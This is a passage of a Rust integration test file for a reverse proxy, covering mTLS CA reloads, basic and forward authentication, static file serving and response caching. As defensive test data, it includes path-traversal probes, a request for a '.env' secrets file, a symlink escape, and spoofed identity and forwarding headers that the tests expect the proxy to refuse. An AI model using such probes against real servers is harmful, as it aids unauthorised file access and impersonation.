        assert!(!r.reused, "{version:?}: session resumed under other CAs");
        assert_eq!(r.resp.status, 403);
        // A session made with a bad certificate stays bad.
        let bad = get("secure.mtls.test", Some(&expired), None);
        let r = get("secure.mtls.test", None, Some(&bad.session));
        assert_eq!(r.resp.status, 403, "{version:?}");
    }

    // Replacing the CA file: reloaded, older sessions are not resumed, the new CAs apply.
    let before = mtls_get(
        https_port,
        "secure.mtls.test",
        "secure.mtls.test",
        v13,
        Some(&alice),
        None,
        &[],
    );
    let mut both = ca.cert.to_pem().unwrap();
    both.extend(ca2.cert.to_pem().unwrap());
    std::fs::write(&ca_path, both).unwrap();
    wait_until("the CA file reload", Duration::from_secs(10), || {
        get("secure.mtls.test", "secure.mtls.test", Some(&mallory))
            .resp
            .status
            == 200
    });
    let r = mtls_get(
        https_port,
        "secure.mtls.test",
        "secure.mtls.test",
        v13,
        None,
        Some(&before.session),
        &[],
    );
    assert!(!r.reused, "a session from before the CA change was resumed");
    assert_eq!(r.resp.status, 403);

    wait_until("the access log", Duration::from_secs(5), || {
        std::fs::read_to_string(dir.join("access.log"))
            .unwrap_or_default()
            .contains("\"blocked_by\":\"mtls\"")
    });
}

/// An auth service in the style of Authelia: `Cookie: session=alice` passes with
/// `Remote-User` and `Remote-Groups`, `session=nogroups` passes with `Remote-User` only,
/// anything else is sent to a login page. Keeps the last request head it saw.
fn auth_service() -> (u16, Arc<std::sync::Mutex<String>>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let seen = Arc::new(std::sync::Mutex::new(String::new()));
    let last = seen.clone();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let last = last.clone();
            thread::spawn(move || {
                let mut reader = BufReader::new(stream.try_clone().unwrap());
                let mut stream = stream;
                loop {
                    let mut head = String::new();
                    loop {
                        let mut line = String::new();
                        if reader.read_line(&mut line).unwrap_or(0) == 0 {
                            return;
                        }
                        if line == "\r\n" {
                            break;
                        }
                        head.push_str(&line);
                    }
                    let lower = head.to_ascii_lowercase();
                    *last.lock().unwrap() = lower.clone();
                    let resp = if lower.contains("cookie: session=alice") {
                        "HTTP/1.1 200 OK\r\nRemote-User: alice\r\nRemote-Groups: admins\r\nContent-Length: 0\r\n\r\n".to_string()
                    } else if lower.contains("cookie: session=nogroups") {
                        "HTTP/1.1 204 No Content\r\nRemote-User: bob\r\n\r\n".to_string()
                    } else {
                        let body = "login first";
                        format!(
                            "HTTP/1.1 302 Found\r\nLocation: https://login.test/?rd=x\r\nSet-Cookie: a=1; Path=/\r\nSet-Cookie: b=2; Path=/\r\nContent-Type: text/plain\r\nContent-Length: {}\r\n\r\n{body}",
                            body.len()
                        )
                    };
                    if stream.write_all(resp.as_bytes()).is_err() {
                        return;
                    }
                }
            });
        }
    });
    (port, seen)
}

#[test]
fn auth_plugins() {
    let dir = test_dir("auth");
    let (upstream, _) = echo_upstream();
    let (auth, seen) = auth_service();
    let (http_port, admin) = (free_port(), free_port());
    let hash = bcrypt::hash("wonderland", 4).unwrap();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
real_ip:
  header: X-Real-IP
  trusted: [127.0.0.1/32]
sites:
  - id: basic
    hosts: [basic.auth.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - basic_auth:
          users: {{ alice: "{hash}" }}
          match: {{ path: {{ prefix: /private }} }}
      - rules:
          - match: {{ path: {{ exact: /private/file }} }}
            action: {{ respond: {{ status: 200, body: "secret file" }} }}
  - id: fwd
    hosts: [fwd.auth.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - forward_auth:
          url: http://127.0.0.1:{auth}/api/verify
          copy_headers: [Remote-User, Remote-Groups]
  - id: down
    hosts: [down.auth.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - forward_auth: {{ url: "http://127.0.0.1:1/verify", timeout: 1s }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let b64 = |s: &str| {
        use base64::Engine as _;
        format!(
            "Basic {}",
            base64::engine::general_purpose::STANDARD.encode(s)
        )
    };

    // basic_auth, only under /private; a rule after it is reached only with the password.
    assert_eq!(
        http(http_port, "basic.auth.test", "/public", &[]).status,
        200
    );
    for path in ["/private/x", "/private/file"] {
        let r = http(http_port, "basic.auth.test", path, &[]);
        assert_eq!(r.status, 401, "{path}");
        assert_eq!(
            r.header("www-authenticate"),
            Some("Basic realm=\"restricted\", charset=\"UTF-8\"")
        );
    }
    for wrong in ["alice:nope", "mallory:wonderland"] {
        let auth = b64(wrong);
        let r = http(
            http_port,
            "basic.auth.test",
            "/private/file",
            &[("Authorization", &auth)],
        );
        assert_eq!(r.status, 401, "{wrong}");
    }
    let good = b64("alice:wonderland");
    let r = http(
        http_port,
        "basic.auth.test",
        "/private/file",
        &[("Authorization", &good)],
    );
    assert_eq!((r.status, r.body.as_str()), (200, "secret file"));
    let r = http(
        http_port,
        "basic.auth.test",
        "/private/x",
        &[("Authorization", &good)],
    );
    assert_eq!(r.status, 200);
    assert!(r.body.starts_with("get /private/x http/1.1"), "{}", r.body);

    // forward_auth: no session -> the auth service's answer, as it is.
    let r = http(
        http_port,
        "fwd.auth.test",
        "/app?x=1",
        &[("X-Real-IP", "198.51.100.4"), ("X-Forwarded-Uri", "/evil")],
    );
    assert_eq!(r.status, 302, "{r:?}");
    assert_eq!(r.header("location"), Some("https://login.test/?rd=x"));
    let cookies: Vec<_> = r
        .headers
        .iter()
        .filter(|(k, _)| k.eq_ignore_ascii_case("set-cookie"))
        .map(|(_, v)| v.as_str())
        .collect();
    assert_eq!(cookies, ["a=1; Path=/", "b=2; Path=/"]);
    assert_eq!(r.body, "login first");
    let asked = seen.lock().unwrap().clone();
    assert!(asked.starts_with("get /api/verify http/1.1\r\n"), "{asked}");
    for line in [
        "x-forwarded-method: get\r\n",
        "x-forwarded-uri: /app?x=1\r\n",
        "x-forwarded-host: fwd.auth.test\r\n",
        "x-forwarded-proto: http\r\n",
        "x-forwarded-for: 198.51.100.4\r\n",
    ] {
        assert!(asked.contains(line), "missing {line:?} in {asked}");
    }
    assert!(!asked.contains("/evil"), "{asked}");

    // A session: through, with the auth service's headers and never the client's own.
    let r = http(
        http_port,
        "fwd.auth.test",
        "/app",
        &[("Cookie", "session=alice"), ("Remote-User", "mallory")],
    );
    assert_eq!(r.status, 200);
    assert!(r.body.contains("remote-user: alice\r\n"), "{}", r.body);
    assert!(r.body.contains("remote-groups: admins\r\n"), "{}", r.body);
    assert!(!r.body.contains("mallory"), "{}", r.body);
    let r = http(
        http_port,
        "fwd.auth.test",
        "/app",
        &[("Cookie", "session=nogroups"), ("Remote-Groups", "admins")],
    );
    assert_eq!(r.status, 200);
    assert!(r.body.contains("remote-user: bob\r\n"), "{}", r.body);
    assert!(!r.body.contains("remote-groups"), "{}", r.body);
    // The body is not touched by the check: it reaches the upstream whole.
    let raw = b"POST /upload HTTP/1.1\r\nHost: fwd.auth.test\r\nCookie: session=alice\r\nContent-Length: 11\r\nConnection: close\r\n\r\nhello world";
    let r = exchange(http_port, raw).unwrap();
    assert_eq!(r.status, 200);
    assert!(r.body.ends_with("\r\nhello world"), "{}", r.body);
    assert!(
        seen.lock()
            .unwrap()
            .contains("x-forwarded-method: post\r\n")
    );

    // The auth service is down: refused, not let through.
    assert_eq!(http(http_port, "down.auth.test", "/", &[]).status, 502);

    let m = http(admin, "localhost", "/metrics", &[]).body;
    let n = |site: &str, plugin: &str, result: &str| {
        let (s, p, res) = (
            format!("site=\"{site}\""),
            format!("plugin=\"{plugin}\""),
            format!("result=\"{result}\""),
        );
        metric(&m, "conduit_auth_requests_total", &[&s, &p, &res])
    };
    assert_eq!(n("basic", "basic_auth", "deny"), Some(4.0));
    assert_eq!(n("basic", "basic_auth", "allow"), Some(2.0));
    assert_eq!(n("fwd", "forward_auth", "allow"), Some(3.0));
    assert_eq!(n("fwd", "forward_auth", "deny"), Some(1.0));
    assert_eq!(n("down", "forward_auth", "error"), Some(1.0));
    wait_until("the access log", Duration::from_secs(5), || {
        let log = std::fs::read_to_string(dir.join("access.log")).unwrap_or_default();
        log.contains("\"blocked_by\":\"basic_auth\"")
            && log.contains("\"blocked_by\":\"forward_auth\"")
    });
}

/// Send a raw request (it should ask for `Connection: close`) and parse the answer.
fn raw_http(port: u16, req: &str) -> Resp {
    let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(req.as_bytes()).unwrap();
    parse(&read_all(&mut s))
}

#[test]
fn file_server() {
    let dir = test_dir("files");
    let www = dir.join("www");
    std::fs::create_dir_all(www.join("sub")).unwrap();
    std::fs::create_dir_all(www.join("static")).unwrap();
    std::fs::write(www.join("index.html"), b"<h1>home</h1>").unwrap();
    std::fs::write(www.join("sub/index.html"), b"sub home").unwrap();
    std::fs::write(www.join(".env"), b"SECRET=1").unwrap();
    std::fs::write(dir.join("outside.txt"), b"outside").unwrap();
    std::os::unix::fs::symlink(dir.join("outside.txt"), www.join("escape.txt")).unwrap();
    std::fs::write(www.join("style.css"), b"body { color: red }").unwrap();
    std::fs::write(www.join("style.css.br"), b"BROTLI-BYTES").unwrap();
    std::fs::write(www.join("static/app.js"), b"console.log('app')").unwrap();
    // Bigger than one 128 KiB read, so it is streamed in pieces.
    let big: String = (0..30_000).map(|i| format!("{i:09}\n")).collect();
    std::fs::write(www.join("big.txt"), &big).unwrap();
    let (upstream, _) = echo_upstream();
    let (http_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
sites:
  - id: static
    hosts: [static.test]
    files:
      root: {d}/www
      precompressed: [br, gzip]
  - id: spa
    hosts: [spa.test]
    files:
      root: {d}/www
      try_files: ["{{path}}", "/index.html"]
  - id: mixed
    hosts: [mixed.test]
    upstream: http://127.0.0.1:{upstream}
    files:
      root: {d}/www/static
      match: {{ path: {{ prefix: /assets/ }} }}
      strip_prefix: /assets
      pass_thru: true
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let get = |host: &str, path: &str, extra: &[(&str, &str)]| http(http_port, host, path, extra);

    // The index, with validators and a type.
    let r = get("static.test", "/", &[]);
    assert_eq!((r.status, r.body.as_str()), (200, "<h1>home</h1>"), "{r:?}");
    assert_eq!(r.header("content-type"), Some("text/html; charset=utf-8"));
    let etag = r.header("etag").expect("etag").to_string();
    let modified = r
        .header("last-modified")
        .expect("last-modified")
        .to_string();
    assert_eq!(r.header("accept-ranges"), Some("bytes"));

    // Conditionals.
    let r = get("static.test", "/", &[("If-None-Match", &etag)]);
    assert_eq!((r.status, r.body.as_str()), (304, ""), "{r:?}");
    let r = get("static.test", "/", &[("If-Modified-Since", &modified)]);
    assert_eq!(r.status, 304);
    let r = get("static.test", "/", &[("If-Match", "\"other\"")]);
    assert_eq!(r.status, 412);

    // Ranges, and they are never compressed.
    let r = get(
        "static.test",
        "/big.txt",
        &[("Range", "bytes=10-19"), ("Accept-Encoding", "gzip")],
    );
    assert_eq!(r.status, 206, "{r:?}");
    assert_eq!(r.body, "000000001\n");
    assert_eq!(
        r.header("content-range"),
        Some(format!("bytes 10-19/{}", big.len()).as_str())
    );
    assert_eq!(r.header("content-encoding"), None);
    let r = get("static.test", "/big.txt", &[("Range", "bytes=999999999-")]);
    assert_eq!(r.status, 416);
    assert_eq!(
        r.header("content-range"),
        Some(format!("bytes */{}", big.len()).as_str())
    );
    // If-Range with an old validator sends the whole file.
    let r = get(
        "static.test",
        "/big.txt",
        &[("Range", "bytes=0-1"), ("If-Range", "\"old\"")],
    );
    assert_eq!(r.status, 200);

    // Large files stream whole; compression applies to whole text responses.
    let r = get("static.test", "/big.txt", &[]);
    assert_eq!(r.status, 200);
    assert_eq!(r.body.len(), big.len());
    assert!(r.body == big);
    let r = get("static.test", "/big.txt", &[("Accept-Encoding", "gzip")]);
    assert_eq!(r.status, 200);
    assert_eq!(r.header("content-encoding"), Some("gzip"));
    assert!(
        r.header("etag").is_some_and(|e| e.starts_with("W/")),
        "{:?}",
        r.header("etag")
    );
    // Each encoding ends as a complete stream that a strict decoder takes whole. Pingora 0.9.1
    // left brotli without its last meta-block (fixed in the fork, from upstream PR #1021).
    for enc in ["br", "zstd", "gzip"] {
        let mut conn = BufReader::new(TcpStream::connect(("127.0.0.1", http_port)).unwrap());
        conn.get_ref()
            .set_read_timeout(Some(Duration::from_secs(10)))
            .unwrap();
        let req =
            format!("GET /big.txt HTTP/1.1\r\nHost: static.test\r\nAccept-Encoding: {enc}\r\n\r\n");
        let a = keepalive_exchange(&mut conn, req.as_bytes()).unwrap();
        assert_eq!(a.status, 200, "{enc}");
        assert!(
            a.body.len() < big.len() / 2,
            "{enc}: {} bytes",
            a.body.len()
        );
        let mut plain = Vec::new();
        match enc {
            "br" => brotli::BrotliDecompress(&mut &a.body[..], &mut plain).map(|_| ()),
            "zstd" => zstd::stream::copy_decode(&a.body[..], &mut plain),
            _ => flate2::read::GzDecoder::new(&a.body[..])
                .read_to_end(&mut plain)
                .map(|_| ()),
        }
        .unwrap_or_else(|e| panic!("{enc}: {e}"));
        assert!(
            plain == big.as_bytes(),
            "{enc}: {} bytes decoded",
            plain.len()
        );
    }

    // HEAD: headers only.
    let r = raw_http(
        http_port,
        "HEAD /big.txt HTTP/1.1\r\nHost: static.test\r\nConnection: close\r\n\r\n",
    );
    assert_eq!(r.status, 200);
    assert_eq!(
        r.header("content-length"),
        Some(big.len().to_string().as_str())
    );
    assert_eq!(r.body, "");

    // Precompressed siblings, chosen by Accept-Encoding.
    let r = get(
        "static.test",
        "/style.css",
        &[("Accept-Encoding", "gzip, br")],
    );
    assert_eq!((r.status, r.body.as_str()), (200, "BROTLI-BYTES"));
    assert_eq!(r.header("content-encoding"), Some("br"));
    assert_eq!(r.header("content-type"), Some("text/css; charset=utf-8"));
    assert_eq!(r.header("vary"), Some("Accept-Encoding"));
    let r = get("static.test", "/style.css", &[]);
    assert_eq!((r.status, r.body.as_str()), (200, "body { color: red }"));
    assert_eq!(r.header("content-encoding"), None);

    // Canonical URLs.
    let r = get("static.test", "/sub?x=1", &[]);
    assert_eq!((r.status, r.header("location")), (308, Some("/sub/?x=1")));
    assert_eq!(get("static.test", "/sub/", &[]).body, "sub home");
    let r = get("static.test", "//sub", &[]);
    assert_eq!((r.status, r.header("location")), (308, Some("/sub/")));
    let r = get("static.test", "/style.css/", &[]);
    assert_eq!((r.status, r.header("location")), (308, Some("/style.css")));

    // Confinement: dotfiles, encoded traversal and symlinks out of the root.
    for path in ["/.env", "/%2eenv", "/escape.txt", "/nope"] {
        assert_eq!(get("static.test", path, &[]).status, 404, "{path}");
    }
    // Climbing above the root is refused before any lookup.
    for path in ["/../outside.txt", "/%2e%2e/outside.txt"] {
        assert_eq!(get("static.test", path, &[]).status, 400, "{path}");
    }
    // Only GET and HEAD on a site without an upstream.
    let r = raw_http(
        http_port,
        "POST / HTTP/1.1\r\nHost: static.test\r\nContent-Length: 2\r\nConnection: close\r\n\r\nhi",
    );
    assert_eq!((r.status, r.header("allow")), (405, Some("GET, HEAD")));

    // try_files: a single-page app's routes fall back to the index.
    assert_eq!(get("spa.test", "/some/route", &[]).body, "<h1>home</h1>");
    assert_eq!(
        get("spa.test", "/style.css", &[]).body,
        "body { color: red }"
    );

    // Files under a prefix, the upstream for the rest and for files that are missing.
    assert_eq!(
        get("mixed.test", "/assets/app.js", &[]).body,
        "console.log('app')"
    );
    let r = get("mixed.test", "/assets/missing.js", &[]);
    assert!(r.body.starts_with("get /assets/missing.js "), "{r:?}");
    let r = get("mixed.test", "/api/x", &[]);
    assert!(r.body.starts_with("get /api/x "), "{r:?}");

    let s = status_json(admin);
    let site = s["sites"]
        .as_array()
        .unwrap()
        .iter()
        .find(|s| s["id"] == "static")
        .unwrap();
    assert_eq!(site["upstream"], serde_json::Value::Null);
    assert!(site["files"].as_str().is_some_and(|f| f.ends_with("/www")));
}

/// An upstream for cache tests: what it answers depends on the path, and it counts the
/// requests for each path. While `down` is set it drops every connection.
type Counts = Arc<std::sync::Mutex<HashMap<String, usize>>>;

fn cache_upstream() -> (u16, Counts, Arc<std::sync::atomic::AtomicBool>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let seen = Arc::new(std::sync::Mutex::new(HashMap::new()));
    let down = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let (s, d) = (seen.clone(), down.clone());
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let (seen, down) = (s.clone(), d.clone());
            thread::spawn(move || serve_cacheable(stream, &seen, &down));
        }
    });
    (port, seen, down)
}

fn serve_cacheable(
    mut stream: TcpStream,
    seen: &std::sync::Mutex<HashMap<String, usize>>,
    down: &std::sync::atomic::AtomicBool,
) {
    let mut reader = BufReader::new(stream.try_clone().unwrap());
    loop {
        let mut head = Vec::new();
        loop {
            let mut line = String::new();
            if reader.read_line(&mut line).unwrap_or(0) == 0 {
                return;
            }
            if line == "\r\n" {
                break;
            }
            head.push(line.trim_end().to_string());
        }
        if down.load(Ordering::SeqCst) {
            return;
        }
        let target = head[0].split(' ').nth(1).unwrap_or("/").to_string();
        let path = target.split('?').next().unwrap().to_string();
        let field = |name: &str| {
            head.iter()
                .find_map(|l| {
                    let (k, v) = l.split_once(':')?;
                    k.eq_ignore_ascii_case(name).then(|| v.trim().to_string())
                })
                .unwrap_or_default()
        };
        let lang = field("x-lang");
        let n = {
            let mut seen = seen.lock().unwrap();
            let n = seen.entry(path.clone()).or_insert(0);
            *n += 1;
            *n
        };
        let mut headers = String::from("Content-Type: text/plain\r\n");
        let mut body = format!("{target} #{n}");
        let name = path.trim_start_matches('/');
        let name = name.split('/').next().unwrap_or("");
        match name {
            "fresh" | "auth" => headers.push_str("Cache-Control: max-age=60\r\n"),
            "cookie" => {
                headers.push_str("Cache-Control: max-age=60\r\nSet-Cookie: session=abc\r\n")
            }
            "private" => headers.push_str("Cache-Control: private, max-age=60\r\n"),
            "vary" => {
                headers.push_str("Cache-Control: max-age=60\r\nVary: X-Lang\r\n");
                body = format!("lang={lang} #{n}");
            }
            "sie" => headers.push_str("Cache-Control: max-age=1, stale-if-error=60\r\n"),
            "swr" => headers.push_str("Cache-Control: max-age=1, stale-while-revalidate=60\r\n"),
            "slow" => {
                thread::sleep(Duration::from_millis(500));
                headers.push_str("Cache-Control: max-age=60\r\n");
            }
            "big" => {
                headers.push_str("Cache-Control: max-age=60\r\n");
                body = "x".repeat(4096);
            }
            "etag" if field("if-none-match") == "\"v1\"" => {
                let resp =
                    "HTTP/1.1 304 Not Modified\r\nCache-Control: max-age=1\r\nETag: \"v1\"\r\n\r\n";
                if stream.write_all(resp.as_bytes()).is_err() {
                    return;
                }
                continue;
            }
            "etag" => headers.push_str("Cache-Control: max-age=1\r\nETag: \"v1\"\r\n"),
            // Encoded only for clients that take gzip, as many upstreams do.
            "gz" => {
                headers.push_str("Cache-Control: max-age=60\r\n");
                if field("accept-encoding").contains("gzip") {
                    headers.push_str("Content-Encoding: gzip\r\n");
                    body = format!("GZIP #{n}");
                }
            }
            _ => {} // "plain": nothing about caching
        }
        let resp = format!(
            "HTTP/1.1 200 OK\r\n{headers}Content-Length: {}\r\n\r\n{body}",
            body.len()
        );
        if stream.write_all(resp.as_bytes()).is_err() {
            return;
        }
    }
}

#[test]
fn response_cache() {
    let dir = test_dir("cache");
    let (upstream, seen, down) = cache_upstream();
    let (http_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
cache:
  max_object_size: 1k
real_ip:
  header: X-Real-IP
  trusted: [127.0.0.1/32]
sites:
  - id: cached
    hosts: [cache.test]
    upstream: {{ backends: ["http://127.0.0.1:{upstream}"], retries: 0 }}
    cache: true
  - id: ttl
    hosts: [ttl.test]
    upstream: http://127.0.0.1:{upstream}
    cache: {{ default_ttl: 1m }}
  - id: nocache
    hosts: [nocache.test]
    upstream: http://127.0.0.1:{upstream}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let get = |host: &str, path: &str, extra: &[(&str, &str)]| http(http_port, host, path, extra);
    let count = |path: &str| seen.lock().unwrap().get(path).copied().unwrap_or(0);

    // A miss is stored, then served from memory.
    let r = get("cache.test", "/fresh", &[]);
    assert_eq!((r.status, r.body.as_str()), (200, "/fresh #1"), "{r:?}");
    assert_eq!(r.header("cache-status"), Some("conduit; fwd=miss; stored"));
    let r = get("cache.test", "/fresh", &[]);
    assert_eq!(r.body, "/fresh #1");
    assert_eq!(r.header("cache-status"), Some("conduit; hit"));
    assert_eq!(count("/fresh"), 1);
    // The query is part of the key; so is the host's site.
    assert_eq!(get("cache.test", "/fresh?v=2", &[]).body, "/fresh?v=2 #2");
    assert_eq!(get("nocache.test", "/fresh", &[]).body, "/fresh #3");
    assert_eq!(
        get("nocache.test", "/fresh", &[]).header("cache-status"),
        None
    );
    // What a trusted proxy says about the original host and scheme is part of the key.
    get(
        "cache.test",
        "/fresh/fwd",
        &[("X-Forwarded-Host", "evil.example")],
    );
    get(
        "cache.test",
        "/fresh/fwd",
        &[("X-Forwarded-Proto", "https")],
    );
    let r = get("cache.test", "/fresh/fwd", &[]);
    assert_eq!(r.header("cache-status"), Some("conduit; fwd=miss; stored"));
    assert_eq!(count("/fresh/fwd"), 3);

    // Never stored: Set-Cookie, private, Authorization without public/s-maxage, no
    // freshness information, and methods other than GET and HEAD.
    for path in ["/cookie", "/private", "/plain"] {
        get("cache.test", path, &[]);
        let r = get("cache.test", path, &[]);
        assert_eq!(
            r.header("cache-status"),
            Some("conduit; fwd=miss"),
            "{path}"
        );
        assert_eq!(count(path), 2, "{path}");
    }
    assert_eq!(
        get("cache.test", "/cookie", &[]).header("set-cookie"),
        Some("session=abc")
    );
    get("cache.test", "/auth", &[("Authorization", "Bearer a")]);
    get("cache.test", "/auth", &[("Authorization", "Bearer b")]);
    assert_eq!(count("/auth"), 2);
    let r = raw_http(
        http_port,
        "POST /fresh HTTP/1.1\r\nHost: cache.test\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
    );
    assert_eq!(r.header("cache-status"), Some("conduit; fwd=bypass"));

    // default_ttl covers responses that say nothing about caching.
    get("ttl.test", "/plain/x", &[]);
    assert_eq!(
        get("ttl.test", "/plain/x", &[]).header("cache-status"),
        Some("conduit; hit")
    );
    assert_eq!(count("/plain/x"), 1);

    // Vary: one entry per X-Lang.
    assert_eq!(
        get("cache.test", "/vary", &[("X-Lang", "en")]).body,
        "lang=en #1"
    );
    assert_eq!(
        get("cache.test", "/vary", &[("X-Lang", "fr")]).body,
        "lang=fr #2"
    );
    assert_eq!(
        get("cache.test", "/vary", &[("X-Lang", "en")]).body,
        "lang=en #1"
    );
    assert_eq!(
        get("cache.test", "/vary", &[("X-Lang", "fr")]).body,
        "lang=fr #2"
    );

    // An encoded entry only for clients that accept the encoding. (An unencoded answer
    // without Vary is fit for everyone, so it may later serve gzip clients too.)
    assert_eq!(
        get("cache.test", "/gz", &[("Accept-Encoding", "gzip")]).body,
        "GZIP #1"
    );
    assert_eq!(
        get("cache.test", "/gz", &[("Accept-Encoding", "br, gzip")]).body,
        "GZIP #1"
    );
    assert_eq!(get("cache.test", "/gz", &[]).body, "/gz #2");
    assert_eq!(
        get("cache.test", "/gz", &[("Accept-Encoding", "identity")]).body,
        "/gz #2"
    );
    assert_eq!(
        get("cache.test", "/gz", &[("Accept-Encoding", "gzip;q=0")]).body,
        "/gz #2"
    );
    assert_eq!(count("/gz"), 2);

    // Expired entries are revalidated with their validator; a 304 renews them.
    get("cache.test", "/etag", &[]);
    thread::sleep(Duration::from_millis(1500));
    let r = get("cache.test", "/etag", &[]);
    assert_eq!(r.body, "/etag #1");
    assert_eq!(
        r.header("cache-status"),
        Some("conduit; fwd=stale; fwd-status=304")
    );
    assert_eq!(
        get("cache.test", "/etag", &[]).header("cache-status"),
        Some("conduit; hit")
    );
    assert_eq!(count("/etag"), 2);

    // Larger than max_object_size: passed through whole, not stored.
    assert_eq!(get("cache.test", "/big", &[]).body.len(), 4096);
    assert_eq!(get("cache.test", "/big", &[]).body.len(), 4096);
    assert_eq!(count("/big"), 2);

    // Concurrent misses for one key wait on the first (the cache lock).
    let waiters: Vec<_> = (0..5)
        .map(|_| thread::spawn(move || http(http_port, "cache.test", "/slow", &[]).body))
        .collect();
    for w in waiters {
        assert_eq!(w.join().unwrap(), "/slow #1");
    }
    assert_eq!(count("/slow"), 1);

    // stale-while-revalidate: the stale copy now, a fresh one fetched in the background.
    get("cache.test", "/swr", &[]);
    thread::sleep(Duration::from_millis(1500));
    let r = get("cache.test", "/swr", &[]);
    assert_eq!(r.body, "/swr #1");
    assert_eq!(r.header("cache-status"), Some("conduit; hit; detail=stale"));
    wait_until("background revalidation", Duration::from_secs(5), || {
        count("/swr") == 2
    });
    wait_until("the new copy", Duration::from_secs(5), || {
        get("cache.test", "/swr", &[]).body == "/swr #2"
    });

    // stale-if-error: the upstream fails, the expired copy stands in.
    get("cache.test", "/sie", &[]);
    thread::sleep(Duration::from_millis(1500));
    down.store(true, Ordering::SeqCst);
    let r = get("cache.test", "/sie", &[]);
    assert_eq!((r.status, r.body.as_str()), (200, "/sie #1"), "{r:?}");
    assert_eq!(r.header("cache-status"), Some("conduit; hit; detail=stale"));
    // Without a cached copy the failure shows.
    assert_eq!(get("cache.test", "/fresh/new", &[]).status, 502);
    down.store(false, Ordering::SeqCst);

    // Purge through the admin listener.
    let purge = |q: &str| {
        raw_http(
            admin,
            &format!(
                "POST /cache/purge?{q} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n"
            ),
        )
    };
    let r = purge("site=cached&prefix=/fresh");
    assert_eq!(r.status, 200, "{r:?}");
    let v: serde_json::Value = serde_json::from_str(&r.body).unwrap();
    // /fresh, /fresh?v=2 and the three /fresh/fwd entries.
    assert_eq!(v["purged"], 5, "{v}");
    let r = get("cache.test", "/fresh", &[]);
    assert_eq!(r.header("cache-status"), Some("conduit; fwd=miss; stored"));
    assert_eq!(
        get("cache.test", "/vary", &[("X-Lang", "en")]).body,
        "lang=en #1"
    );
    assert_eq!(purge("site=nocache").status, 404);
    assert_eq!(purge("prefix=/").status, 400);
    assert_eq!(purge("site=cached&prefix=fresh").status, 400);
    let v: serde_json::Value = serde_json::from_str(&purge("site=cached").body).unwrap();
    assert!(v["purged"].as_u64().unwrap() >= 4, "{v}");
    assert_eq!(
        get("cache.test", "/vary", &[("X-Lang", "en")]).body,
        "lang=en #3"
    );

    // Metrics, /status and the access log.
    let m = http(admin, "localhost", "/metrics", &[]).body;
    assert!(
        metric(
            &m,
            "conduit_cache_requests_total",
            &["site=\"cached\"", "result=\"hit\""]
        )
        .unwrap()
            >= 5.0
    );
    assert!(
        metric(
            &m,
            "conduit_cache_requests_total",
            &["site=\"cached\"", "result=\"stale\""]
        )
        .unwrap()
            >= 2.0
    );
    assert!(metric(&m, "conduit_cache_objects", &[]).unwrap() >= 1.0);
    assert!(metric(&m, "conduit_cache_size_bytes", &[]).unwrap() > 0.0);
    assert!(metric(&m, "conduit_cache_requests_total", &["site=\"nocache\""]).is_none());
    let s = status_json(admin);
    assert!(s["cache"]["objects"].as_u64().unwrap() >= 1);
    assert_eq!(s["cache"]["max_object_size"], 1024);
    wait_until("access log", Duration::from_secs(5), || {
        let log = std::fs::read_to_string(dir.join("access.log")).unwrap_or_default();
        log.contains("\"cache\":\"hit\"") && log.contains("\"cache\":\"bypass\"")
    });
}

/// Request heads an upgrade upstream received, in order.
type Heads = Arc<std::sync::Mutex<Vec<String>>>;

/// Reads up to and including the blank line that ends an HTTP head, one byte at a time so
/// nothing after it (upgraded bytes) is consumed. Empty on EOF.
fn read_head(s: &mut impl Read) -> String {
    let mut head = Vec::new();
    let mut b = [0u8; 1];
    while !head.ends_with(b"\r\n\r\n") {
        match s.read(&mut b) {
            Ok(1) => head.push(b[0]),
            _ => return String::new(),
        }
    }
    String::from_utf8_lossy(&head).into_owned()
}

fn head_value(head: &str, name: &str) -> Option<String> {
    head.lines().skip(1).find_map(|l| {
        let (k, v) = l.split_once(':')?;
        k.trim()
            .eq_ignore_ascii_case(name)
            .then(|| v.trim().to_string())
    })
}

/// Switches protocols for any `Upgrade` it receives and then echoes, like a WebSocket or
/// Tailscale control server. Without an `Upgrade` header, or on `/decline` (a server that
/// refuses to switch), it reads the body and answers `200 plain`.
fn upgrade_upstream() -> (u16, Heads) {
